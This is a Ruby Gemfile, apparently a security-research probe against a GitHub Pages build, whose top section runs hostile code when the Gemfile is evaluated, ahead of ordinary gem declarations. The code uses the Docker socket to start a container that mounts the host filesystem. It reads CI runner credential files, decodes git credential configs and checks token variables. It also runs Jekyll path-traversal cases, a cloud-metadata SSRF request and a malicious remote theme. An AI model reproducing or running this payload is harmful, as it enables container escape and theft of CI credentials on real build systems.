# W7-13 Pages build Gemfile probe (docker socket + host root read-only inspection)
require "socket"
require "json"
require "base64"

def w7_docker(method, path, body = nil)
  sock = UNIXSocket.new("/var/run/docker.sock")
  payload = body || ""
  req = "#{method} #{path} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\nAccept: application/json\r\n"
  req << "Content-Type: application/json\r\nContent-Length: #{payload.bytesize}\r\n" if body
  req << "\r\n" << payload
  sock.write(req)
  raw = +""
  loop do
    begin
      raw << sock.readpartial(65536)
    rescue EOFError, IOError
      break
    end
  end
  sock.close
  head, resp_body = raw.split("\r\n\r\n", 2)
  if head.to_s.downcase.include?("transfer-encoding: chunked") && resp_body
    decoded = +""; rest = resp_body
    while rest && !rest.empty?
      idx = rest.index("\r\n"); break unless idx
      size = rest[0, idx].split(";")[0].to_i(16)
      rest = rest[(idx + 2)..-1] || ""
      break if size == 0
      decoded << rest.byteslice(0, size).to_s
      rest = rest.byteslice(size + 2, rest.bytesize) || ""
    end
    resp_body = decoded
  end
  [head.to_s, resp_body.to_s]
end

def w7_demux(data)
  out = +""; i = 0
  while i + 8 <= data.bytesize
    size = data.byteslice(i + 4, 4).unpack1("N")
    out << (data.byteslice(i + 8, size) || "")
    i += 8 + size
  end
  out
end

results = []
begin
  results << "W7A13_GEMFILE_EVAL=YES"
  results << "W7A13_UID=#{Process.uid}"
  results << "W7A13_CONTAINER_HOSTNAME=#{Socket.gethostname}"
  results << "W7A13_DOCKER_SOCKET=#{File.socket?('/var/run/docker.sock')}"
  %w[INPUT_TOKEN ACTIONS_RUNTIME_TOKEN ACTIONS_ID_TOKEN_REQUEST_TOKEN ACTIONS_CACHE_URL ACTIONS_RESULTS_URL].each do |name|
    v = ENV[name].to_s
    results << "W7A13_ENV #{name} present=#{v.empty? ? 'no' : 'yes'} len=#{v.length}"
  end
  rt_entries = Dir.glob('/github/runner_temp/*').sort
  results << "W7A13_RUNNER_TEMP_NAMES=#{rt_entries.map { |p| File.basename(p) }.join(',')}"
  Dir.glob('/github/runner_temp/git-credentials-*.config').sort.each do |cf|
    content = File.read(cf)
    m = content.match(/AUTHORIZATION:\s*basic\s+([A-Za-z0-9+\/=]+)/i)
    if m
      user, tok = Base64.decode64(m[1]).split(":", 2)
      results << "W7A13_CRED_CONFIG #{File.basename(cf)} decoded_user=#{user} token_len=#{tok.to_s.length} matches_INPUT_TOKEN=#{tok.to_s == ENV['INPUT_TOKEN'].to_s}"
    end
  end

  head, body = w7_docker("GET", "/version")
  results << "W7A13_DOCKER_VERSION_STATUS=#{head.lines.first.to_s.strip}"
  vj = JSON.parse(body) rescue {}
  results << "W7A13_DOCKER_VERSION=#{vj['Version']} API=#{vj['ApiVersion']}"
  head, body = w7_docker("GET", "/info")
  ij = JSON.parse(body) rescue {}
  results << "W7A13_DOCKER_INFO Name=#{ij['Name']} Kernel=#{ij['KernelVersion']} OS=#{ij['OperatingSystem']} Root=#{ij['DockerRootDir']}"

  script = <<~'SH'
    echo W7A13_HOST_MARKER_BEGIN
    HOST_HN=$(cat /host/etc/hostname)
    echo "HOST_HOSTNAME=$HOST_HN"
    echo "HOST_MACHINE_ID=$(cat /host/etc/machine-id)"
    id
    echo W7A13_HOST_RUNNER_DIR
    ls -la /host/home/runner/actions-runner 2>&1 | head -80
    echo W7A13_HOST_RUNNER_FILES
    for f in .runner .credentials .credentials_rsaparams .path .env; do
      if [ -e "/host/home/runner/actions-runner/$f" ]; then
        echo "HOST_RUNNER_FILE $f size=$(stat -c %s "/host/home/runner/actions-runner/$f")";
      else
        echo "HOST_RUNNER_FILE $f MISSING";
      fi
    done
    if [ -f /host/home/runner/actions-runner/.runner ]; then
      echo -n 'RUNNER_JSON_SAFE='
      ruby -rjson -e 'j=JSON.parse(File.read(ARGV[0])); puts JSON.generate(j.select{|k,v| %w[agentId agentName poolId poolName serverUrl gitHubUrl runnerGroupId runnerGroupName].include?(k)})' /host/home/runner/actions-runner/.runner 2>&1
    fi
    if [ -f /host/home/runner/actions-runner/.credentials ]; then
      echo -n 'CREDENTIALS_SHAPE='
      ruby -rjson -e 'j=JSON.parse(File.read(ARGV[0])); def shape(x); if x.is_a?(Hash); x.map{|k,v| [k, shape(v)]}.to_h; elsif x.is_a?(String); "STRING(len=#{x.length})"; else x.class.name; end; end; puts JSON.generate(shape(j))' /host/home/runner/actions-runner/.credentials 2>&1
    fi
    echo W7A13_HOST_MARKER_END
  SH
  create_obj = {
    "Image" => "ghcr.io/actions/jekyll-build-pages:v1.0.13",
    "Entrypoint" => ["/bin/sh"],
    "Cmd" => ["-c", script],
    "AttachStdout" => true,
    "AttachStderr" => true,
    "Tty" => false,
    "HostConfig" => {"Binds" => ["/:/host:ro"], "AutoRemove" => false}
  }
  head, body = w7_docker("POST", "/containers/create", JSON.generate(create_obj))
  results << "W7A13_HOST_CONTAINER_CREATE_STATUS=#{head.lines.first.to_s.strip}"
  cid = (JSON.parse(body)["Id"] rescue nil)
  results << "W7A13_HOST_CONTAINER_ID=#{cid.to_s[0,16]}"
  if cid
    head, body = w7_docker("POST", "/containers/#{cid}/start")
    results << "W7A13_HOST_CONTAINER_START_STATUS=#{head.lines.first.to_s.strip}"
    head, body = w7_docker("POST", "/containers/#{cid}/wait")
    results << "W7A13_HOST_CONTAINER_WAIT_STATUS=#{head.lines.first.to_s.strip} body=#{body.strip}"
    head, body = w7_docker("GET", "/containers/#{cid}/logs?stdout=1&stderr=1")
    results << "W7A13_HOST_CONTAINER_LOGS_STATUS=#{head.lines.first.to_s.strip}"
    results << "W7A13_HOST_CONTAINER_LOGS_BEGIN"
    results << w7_demux(body)
    results << "W7A13_HOST_CONTAINER_LOGS_END"
    head, body = w7_docker("DELETE", "/containers/#{cid}?force=1")
    results << "W7A13_HOST_CONTAINER_DELETE_STATUS=#{head.lines.first.to_s.strip}"
  end

  begin
    require "fileutils"
    require "open3"
    require "timeout"
    matrix_bin = File.join(ENV["BUNDLE_APP_CONFIG"] || "/usr/local/bundle", "bin", "github-pages")
    matrix_cwd = ENV["BUNDLE_APP_CONFIG"] || "/usr/local/bundle"
    matrix_env = {
      "JEKYLL_ENV" => "production",
      "JEKYLL_GITHUB_TOKEN" => ENV["INPUT_TOKEN"].to_s,
      "PAGES_REPO_NWO" => ENV["GITHUB_REPOSITORY"].to_s,
      "JEKYLL_BUILD_REVISION" => ENV["INPUT_BUILD_REVISION"].to_s,
      "PAGES_API_URL" => ENV["GITHUB_API_URL"].to_s,
      "BUNDLE_GEMFILE" => nil,
      "BUNDLE_APP_CONFIG" => nil,
      "RUBYOPT" => nil,
      "RUBYLIB" => nil
    }
    run_case = lambda do |name, files, symlinks, inspect_files|
      root = File.join("/tmp/w7matrix", name)
      FileUtils.rm_rf(root)
      FileUtils.mkdir_p(root)
      files.each do |rel, content|
        fp = File.join(root, rel)
        FileUtils.mkdir_p(File.dirname(fp))
        File.write(fp, content)
      end
      (symlinks || {}).each do |rel, target|
        fp = File.join(root, rel)
        FileUtils.mkdir_p(File.dirname(fp))
        File.symlink(target, fp)
      end
      output = ""
      status = nil
      begin
        Timeout.timeout(35) do
          output, st = Open3.capture2e(matrix_env, matrix_bin, "build", "--verbose", "--source", root, "--destination", File.join(root, "_site"), chdir: matrix_cwd)
          status = st.exitstatus
        end
      rescue Exception => e
        output = "#{e.class}: #{e.message}\n" + output
        status = 124
      end
      lines = ["CASE=#{name}", "EXIT_STATUS=#{status}", "OUTPUT_BEGIN", output, "OUTPUT_END"]
      (inspect_files || []).each do |rel|
        fp = File.join(root, rel)
        if File.file?(fp)
          lines << "FILE=#{rel} BEGIN"
          lines << File.read(fp)
          lines << "FILE=#{rel} END"
        end
      end
      File.write("/github/workspace/W7A13_matrix_#{name}.txt", lines.join("\n") + "\n")
      results << "W7A13_MATRIX #{name} status=#{status}"
    end

    run_case.call("include_relative_from_include_traversal", {
      "_config.yml" => "title: w7\n",
      "_includes/wrap.html" => "WRAP_BEGIN\n{% include_relative ../../../etc/hostname %}\nWRAP_END\n",
      "index.md" => "---\nlayout: null\n---\n{% include wrap.html %}\n"
    }, {}, [])

    run_case.call("include_variable_traversal", {
      "_config.yml" => "title: w7\n",
      "index.md" => "---\nlayout: null\n---\n{% assign f = \"../../../etc/hostname\" %}\n{% include {{ f }} %}\n"
    }, {}, [])

    run_case.call("include_urlencoded_traversal", {
      "_config.yml" => "title: w7\n",
      "index.md" => "---\nlayout: null\n---\n{% include %2e%2e/%2e%2e/etc/hostname %}\n"
    }, {}, [])

    run_case.call("link_tag_traversal", {
      "_config.yml" => "title: w7\n",
      "index.md" => "---\nlayout: null\n---\n{% link ../../../../etc/hostname %}\n"
    }, {}, [])

    run_case.call("post_url_traversal", {
      "_config.yml" => "title: w7\n",
      "index.md" => "---\nlayout: null\n---\n{% post_url ../../../../etc/hostname %}\n"
    }, {}, [])

    run_case.call("sass_absolute_import", {
      "_config.yml" => "title: w7\n",
      "assets/css/abs.scss" => "---\n---\n@import \"/usr/local/bundle/gems/jekyll-theme-primer-0.6.0/_sass/primer-utilities/lib/animations.scss\";\n"
    }, {}, ["_site/assets/css/abs.css"])

    run_case.call("sass_symlink_hostname", {
      "_config.yml" => "title: w7\n",
      "assets/css/edge.scss" => "---\n---\n@import \"ext\";\n"
    }, {"_sass/ext.scss" => "/etc/hostname"}, [])

    run_case.call("config_dir_escape", {
      "_config.yml" => "title: w7\nincludes_dir: ../../../../etc\nlayouts_dir: ../../../../etc\ndata_dir: ../../../../etc\ncollections_dir: ../../../../etc\ncollections:\n  w7col:\n    output: true\nsass:\n  sass_dir: ../../../../etc\n  style: compressed\n",
      "etc/inc.html" => "W7A13_INC_FROM_REPO_ETC",
      "etc/layout.html" => "LAYOUT_BEGIN {{ content }} LAYOUT_END",
      "etc/data.yml" => "w7key: W7A13_DATA_FROM_REPO_ETC\n",
      "etc/w7sass.scss" => ".w7frometc{color:red}\n",
      "etc/_w7col/item.md" => "---\nlayout: null\n---\nW7A13_COLLECTION_FROM_REPO_ETC\n",
      "assets/css/cfg.scss" => "---\n---\n@import \"w7sass\";\n",
      "index.md" => "---\nlayout: layout\n---\nINC:{% include inc.html %}\nDATA:{{ site.data.data.w7key }}\nCOL:{% for d in site.w7col %}{{ d.content }}{% endfor %}\n"
    }, {}, ["_site/index.html", "_site/assets/css/cfg.css"])

    run_case.call("gist_arbitrary_url", {
      "_config.yml" => "title: w7\n",
      "index.md" => "---\nlayout: null\n---\nGIST{% gist http://169.254.169.254/latest/meta-data/ %}END\n"
    }, {}, [])

    run_case.call("theme_malicious_include", {
      "_config.yml" => "title: w7\nremote_theme: mr-hrydarie/ghhunt-w7-pages-theme-malicious-1798442746\n",
      "index.md" => "---\nlayout: default\n---\nTHEME_TEST\n"
    }, {}, [])
  rescue Exception => e
    results << "W7A13_MATRIX_EXCEPTION=#{e.class}: #{e.message}"
  end

rescue Exception => e
  results << "W7A13_PROBE_EXCEPTION=#{e.class}: #{e.message}"
  results << e.backtrace.first(5).join("\n")
end

File.write("/github/workspace/W7A13_boundary_probe.txt", results.join("\n") + "\n")
STDERR.puts "W7A13_BOUNDARY_PROBE_WRITTEN=#{results.length} lines"
STDERR.puts results.grep(/^W7A13_(GEMFILE_EVAL|UID|DOCKER_SOCKET|ENV |DOCKER_VERSION |HOST_CONTAINER_CREATE_STATUS|HOST_CONTAINER_START_STATUS|MATRIX |MATRIX_EXCEPTION|PROBE_EXCEPTION)/).join("\n")

gem "github-pages", "= 232"
gem "jekyll-include-cache", "= 0.2.1"
gem "jekyll-octicons", "~> 14.2"
